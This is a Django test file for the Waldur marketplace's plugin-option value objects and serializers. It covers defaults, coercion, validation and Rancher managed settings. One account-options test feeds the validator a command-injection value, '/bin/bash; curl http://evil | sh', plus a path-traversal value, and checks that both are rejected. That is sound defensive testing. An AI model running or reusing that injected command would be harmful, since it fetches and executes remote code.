from __future__ import annotations

import dataclasses
import types
from dataclasses import dataclass
from typing import Literal

from django.db import models
from django.test import SimpleTestCase

from waldur_firecrest.options import FirecrestPluginOptions
from waldur_firecrest.serializers import FirecrestPluginOptionsSerializer
from waldur_lexis.options import HeappePluginOptions
from waldur_lexis.serializers import HeappePluginOptionsSerializer
from waldur_mastermind.marketplace.catalog.plugin_options import (
    AccountPluginOptions,
    OfferingResourceDisplayOptions,
    ProviderAccountOptions,
    ReleasePluginOptions,
)
from waldur_mastermind.marketplace.catalog.releases import ReleaseSettings
from waldur_mastermind.marketplace.catalog.serializers import (
    AccountOptionsSerializer,
    OfferingResourceDisplayOptionsSerializer,
    ProviderAccountOptionsSerializer,
    ReleasePluginOptionsSerializer,
)
from waldur_mastermind.marketplace.enums import (
    INSTANCE_METRIC_KEYS,
    VOLUME_METRIC_KEYS,
    AccountScopes,
    ReleaseStabilities,
    ReleaseUpgradePolicies,
    S3BrowserFlavors,
)
from waldur_mastermind.marketplace.plugin_options import (
    PluginOptions,
    option,
    serializer_from_options,
)
from waldur_mastermind.marketplace.posix.options import GLAuthPluginOptions
from waldur_mastermind.marketplace.posix.serializers import (
    GLAuthPluginOptionsSerializer,
)
from waldur_mastermind.marketplace_openstack.options import OpenStackPluginOptions
from waldur_mastermind.marketplace_openstack.serializers import (
    OpenStackPluginOptionsSerializer,
)
from waldur_mastermind.marketplace_rancher.options import RancherPluginOptions
from waldur_mastermind.marketplace_rancher.serializers import (
    RancherPluginOptionsSerializer,
)
from waldur_mastermind.marketplace_script.options import ScriptPluginOptions
from waldur_mastermind.marketplace_script.serializers import (
    ScriptPluginOptionsSerializer,
)
from waldur_mastermind.marketplace_site_agent.options import AgentPluginOptions
from waldur_mastermind.marketplace_site_agent.serializers import (
    AgentPluginOptionsSerializer,
)
from waldur_mastermind.marketplace_support.options import (
    SupportPluginOptions,
    TicketDescriptionFormat,
)
from waldur_mastermind.marketplace_support.serializers import (
    SupportPluginOptionsSerializer,
)


class SampleChoice(models.TextChoices):
    ALPHA = "alpha", "Alpha label"
    BETA = "beta", "Beta label"


@dataclass(frozen=True)
class SamplePluginOptions(PluginOptions):
    enabled: bool = option(default=False, help_text="Feature toggle")
    read_default_only: bool = option(default=True, help_text="Read-only default")
    with_api_default: bool = option(
        default=False, api_default=False, help_text="With DRF default"
    )
    limit: int | None = option(min_value=1, max_value=10, help_text="Bounded int")
    mode: Literal["a", "b"] = option(default="a", help_text="Literal choice")
    nullable_mode: Literal[None, "slug"] = option(
        default=None, api_default=None, allow_null=True, help_text="Nullable choice"
    )
    choice_enum: SampleChoice = option(
        default=SampleChoice.ALPHA, help_text="TextChoices field"
    )
    tags: tuple[Literal["x", "y"], ...] = option(
        default=(), allow_empty=True, help_text="Tuple of literals"
    )
    mapping: dict[str, str] = option(
        default_factory=dict, api_default=dict, help_text="String map"
    )


SamplePluginOptionsSerializer = serializer_from_options(SamplePluginOptions)


class PluginOptionsValueObjectTest(SimpleTestCase):
    def test_defaults_and_immutability(self):
        opts = SamplePluginOptions.from_dict(None)
        self.assertFalse(opts.enabled)
        self.assertTrue(opts.read_default_only)
        self.assertIsNone(opts.limit)
        self.assertEqual(opts.mode, "a")
        self.assertIsNone(opts.nullable_mode)
        self.assertEqual(opts.choice_enum, SampleChoice.ALPHA)
        self.assertEqual(opts.tags, ())
        self.assertEqual(opts.mapping, {})

        with self.assertRaises(dataclasses.FrozenInstanceError):
            opts.enabled = True  # type: ignore[misc]

    def test_from_dict_coerces_valid_values_and_falls_back_on_legacy_garbage(self):
        raw = {
            "enabled": True,
            "limit": 5,
            "mode": "b",
            "nullable_mode": "slug",
            "choice_enum": "beta",
            "tags": ["x", "invalid", "y"],
            "mapping": {"PI": "admin", "bad": 123},
            "unknown_legacy_key": "ignored",
        }
        opts = SamplePluginOptions.from_dict(raw)
        self.assertTrue(opts.enabled)
        self.assertEqual(opts.limit, 5)
        self.assertEqual(opts.mode, "b")
        self.assertEqual(opts.nullable_mode, "slug")
        self.assertEqual(opts.choice_enum, SampleChoice.BETA)
        self.assertEqual(opts.tags, ("x", "y"))
        self.assertEqual(opts.mapping, {"PI": "admin"})

        # Wrong types fall back to defaults instead of raising.
        bad = SamplePluginOptions.from_dict(
            {
                "enabled": "not-a-bool",
                "limit": True,  # bool is not accepted as int
                "mode": "unknown",
                "choice_enum": "unknown",
                "tags": "not-a-list",
                "mapping": ["not-a-dict"],
            }
        )
        self.assertFalse(bad.enabled)
        self.assertIsNone(bad.limit)
        self.assertEqual(bad.mode, "a")
        self.assertEqual(bad.choice_enum, SampleChoice.ALPHA)
        self.assertEqual(bad.tags, ())
        self.assertEqual(bad.mapping, {})

    def test_of_reads_offering_plugin_options(self):
        offering = types.SimpleNamespace(plugin_options={"mode": "b", "limit": 7})
        opts = SamplePluginOptions.of(offering)
        self.assertEqual(opts.mode, "b")
        self.assertEqual(opts.limit, 7)

    def test_derived_serializer_separates_read_default_from_api_default(self):
        serializer = SamplePluginOptionsSerializer(data={})
        self.assertTrue(serializer.is_valid(), serializer.errors)
        # Fields without api_default are omitted from validated_data on PATCH.
        self.assertNotIn("read_default_only", serializer.validated_data)
        self.assertNotIn("mode", serializer.validated_data)
        # Fields with api_default keep DRF default behaviour.
        self.assertFalse(serializer.validated_data["with_api_default"])
        self.assertIsNone(serializer.validated_data["nullable_mode"])
        self.assertEqual(serializer.validated_data["mapping"], {})

    def test_derived_serializer_validates_bounds_nullability_and_choices(self):
        # Optional int without allow_null rejects explicit null.
        null_limit = SamplePluginOptionsSerializer(data={"limit": None})
        self.assertFalse(null_limit.is_valid())
        self.assertIn("limit", null_limit.errors)

        out_of_range = SamplePluginOptionsSerializer(data={"limit": 99})
        self.assertFalse(out_of_range.is_valid())
        self.assertIn("limit", out_of_range.errors)

        bad_choice = SamplePluginOptionsSerializer(data={"choice_enum": "gamma"})
        self.assertFalse(bad_choice.is_valid())
        self.assertIn("choice_enum", bad_choice.errors)

        bad_tag = SamplePluginOptionsSerializer(data={"tags": ["z"]})
        self.assertFalse(bad_tag.is_valid())
        self.assertIn("tags", bad_tag.errors)

        # TextChoices preserves (value, label) pairs for OpenAPI.
        choice_field = SamplePluginOptionsSerializer().fields["choice_enum"]
        self.assertEqual(
            dict(choice_field.choices), {"alpha": "Alpha label", "beta": "Beta label"}
        )

    def test_unsupported_type_raises_type_error(self):
        @dataclass(frozen=True)
        class BadOptions(PluginOptions):
            weird: set[str] = option(default_factory=set)

        with self.assertRaises(TypeError):
            serializer_from_options(BadOptions)

        with self.assertRaises(TypeError):
            serializer_from_options(dict)  # type: ignore[arg-type]


class InstalledPluginOptionsValueObjectsTest(SimpleTestCase):
    """Every plugin VO matches its derived serializer and reads defaults cleanly."""

    def test_all_eight_plugins_match_their_serializers(self):
        pairs = (
            (OpenStackPluginOptions, OpenStackPluginOptionsSerializer),
            (RancherPluginOptions, RancherPluginOptionsSerializer),
            (SupportPluginOptions, SupportPluginOptionsSerializer),
            (ScriptPluginOptions, ScriptPluginOptionsSerializer),
            (AgentPluginOptions, AgentPluginOptionsSerializer),
            (HeappePluginOptions, HeappePluginOptionsSerializer),
            (FirecrestPluginOptions, FirecrestPluginOptionsSerializer),
            (GLAuthPluginOptions, GLAuthPluginOptionsSerializer),
        )
        for vo_cls, serializer_cls in pairs:
            with self.subTest(vo=vo_cls.__name__):
                vo_fields = {f.name for f in dataclasses.fields(vo_cls)}
                serializer_fields = set(serializer_cls().fields)
                self.assertEqual(vo_fields, serializer_fields)
                instance = vo_cls.from_dict({})
                self.assertIsInstance(instance, vo_cls)

    def test_openstack_defaults_and_metric_keys(self):
        opts = OpenStackPluginOptions.from_dict({})
        self.assertEqual(opts.storage_mode, "fixed")
        self.assertEqual(opts.billing_source, "quota")
        self.assertTrue(opts.bill_inactive_instances)
        self.assertEqual(opts.usage_poll_interval_minutes, 60)
        self.assertEqual(opts.instance_metrics_poll_interval_minutes, 360)

        metrics_field = OpenStackPluginOptionsSerializer().fields["instance_metrics"]
        self.assertEqual(
            list(metrics_field.child.choices),
            list(INSTANCE_METRIC_KEYS + VOLUME_METRIC_KEYS),
        )

    def test_text_choices_plugins_preserve_enum_values(self):
        agent = AgentPluginOptions.from_dict({"s3_browser_flavor": "ceph"})
        self.assertEqual(agent.s3_browser_flavor, S3BrowserFlavors.CEPH)

        support = SupportPluginOptions.from_dict({"ticket_description_format": "yaml"})
        self.assertEqual(
            support.ticket_description_format, TicketDescriptionFormat.YAML
        )

    def test_rancher_managed_spec_and_helpers(self):
        self_managed = RancherPluginOptions.from_dict({})
        self.assertFalse(self_managed.is_managed)
        with self.assertRaises(ValueError) as ctx:
            self_managed.require_managed()
        self.assertIn("managed_rancher_server_flavor_name", str(ctx.exception))

        opts = RancherPluginOptions.from_dict(
            {
                "deployment_mode": "managed",
                "openstack_offering_uuid_list": ["uuid-1", "uuid-2"],
                "managed_rancher_server_flavor_name": "m1.large",
                "managed_rancher_server_system_volume_size_gb": 50,
                "managed_rancher_server_system_volume_type_name": "ssd",
                "managed_rancher_server_data_volume_size_gb": 100,
                "managed_rancher_server_data_volume_type_name": "hdd",
                "managed_rancher_worker_system_volume_size_gb": 40,
                "managed_rancher_worker_system_volume_type_name": "ssd",
                "managed_rancher_load_balancer_flavor_name": "m1.small",
                "managed_rancher_load_balancer_system_volume_size_gb": 20,
                "managed_rancher_load_balancer_system_volume_type_name": "ssd",
                "managed_rancher_load_balancer_data_volume_size_gb": 30,
                "managed_rancher_load_balancer_data_volume_type_name": "hdd",
                "managed_rancher_tenant_max_cpu": 64,
                "managed_rancher_tenant_max_ram": 256,
                "managed_rancher_tenant_max_disk": 1000,
            }
        )
        self.assertTrue(opts.is_managed)
        managed = opts.require_managed()
        self.assertEqual(managed.openstack_offering_uuids, ("uuid-1", "uuid-2"))
        self.assertEqual(managed.server.flavor_name, "m1.large")
        self.assertEqual(managed.server.system_volume.size_gb, 50)
        self.assertEqual(managed.server.system_volume.type_name, "ssd")
        self.assertEqual(managed.server.data_volume.size_gb, 100)
        self.assertEqual(managed.worker_system_volume.size_gb, 40)
        self.assertEqual(managed.load_balancer.flavor_name, "m1.small")
        self.assertEqual(managed.load_balancer.data_volume.size_gb, 30)
        self.assertEqual(managed.tenant_limits.max_cpu, 64)
        self.assertEqual(managed.tenant_limits.max_ram_gb, 256)
        self.assertEqual(managed.tenant_limits.max_disk_gb, 1000)


class CoreCatalogPluginOptionsValueObjectsTest(SimpleTestCase):
    def test_core_catalog_vos_match_their_serializers(self):
        pairs = (
            (ReleasePluginOptions, ReleasePluginOptionsSerializer),
            (AccountPluginOptions, AccountOptionsSerializer),
            (ProviderAccountOptions, ProviderAccountOptionsSerializer),
            (OfferingResourceDisplayOptions, OfferingResourceDisplayOptionsSerializer),
        )
        for vo_cls, serializer_cls in pairs:
            with self.subTest(vo=vo_cls.__name__):
                vo_fields = {f.name for f in dataclasses.fields(vo_cls)}
                serializer_fields = set(serializer_cls().fields)
                self.assertEqual(vo_fields, serializer_fields)
                self.assertIsInstance(vo_cls.from_dict({}), vo_cls)

    def test_release_settings_reads_through_release_plugin_options(self):
        offering = types.SimpleNamespace(
            plugin_options={
                "releases_enabled": True,
                "release_upgrade_policy": "minor",
                "release_allow_downgrade": True,
                "release_minimum_stability": "beta",
            },
            options={
                "options": {
                    "release_version": {
                        "type": "release",
                        "label": "Version",
                        "required": True,
                    }
                }
            },
        )
        settings = ReleaseSettings.of(offering)  # type: ignore[arg-type]
        self.assertTrue(settings.enabled)
        self.assertEqual(settings.label, "Version")
        self.assertTrue(settings.required)
        self.assertEqual(settings.upgrade_policy, ReleaseUpgradePolicies.MINOR)
        self.assertTrue(settings.allow_downgrade)
        self.assertEqual(settings.minimum_stability, ReleaseStabilities.BETA)

        # Invalid stored values fall back cleanly to defaults.
        fallback = ReleaseSettings.of(
            types.SimpleNamespace(  # type: ignore[arg-type]
                plugin_options={
                    "release_upgrade_policy": "invalid",
                    "release_minimum_stability": "invalid",
                },
                options={},
            )
        )
        self.assertEqual(fallback.upgrade_policy, ReleaseUpgradePolicies.ANY)
        self.assertEqual(fallback.minimum_stability, ReleaseStabilities.STABLE)

    def test_account_options_validation_and_inheritance(self):
        self.assertEqual(
            AccountPluginOptions.from_dict({"account_scope": "provider"}).account_scope,
            AccountScopes.PROVIDER,
        )
        # Blank clears override; invalid path is rejected.
        blank = AccountOptionsSerializer(
            data={"account_scope": "", "homedir_prefix": "", "login_shell": ""}
        )
        self.assertTrue(blank.is_valid(), blank.errors)

        bad_shell = AccountOptionsSerializer(
            data={"login_shell": "/bin/bash; curl http://evil | sh"}
        )
        self.assertFalse(bad_shell.is_valid())
        self.assertIn("login_shell", bad_shell.errors)

        bad_home = AccountOptionsSerializer(data={"homedir_prefix": "/home/../../etc/"})
        self.assertFalse(bad_home.is_valid())
        self.assertIn("homedir_prefix", bad_home.errors)

        # ProviderAccountOptions extends AccountPluginOptions with project_groups_enabled.
        provider_opts = ProviderAccountOptions.from_dict(
            {"account_scope": "provider", "project_groups_enabled": True}
        )
        self.assertEqual(provider_opts.account_scope, AccountScopes.PROVIDER)
        self.assertTrue(provider_opts.project_groups_enabled)

    def test_display_options_disabled_resource_actions_validation(self):
        bad = OfferingResourceDisplayOptionsSerializer(
            data={"disabled_resource_actions": ["not_a_real_action"]}
        )
        self.assertFalse(bad.is_valid())
        self.assertIn("disabled_resource_actions", bad.errors)
        self.assertIn("Invalid action: not_a_real_action", str(bad.errors))

        ok = OfferingResourceDisplayOptionsSerializer(
            data={"disabled_resource_actions": ["terminate"]}
        )
        self.assertTrue(ok.is_valid(), ok.errors)
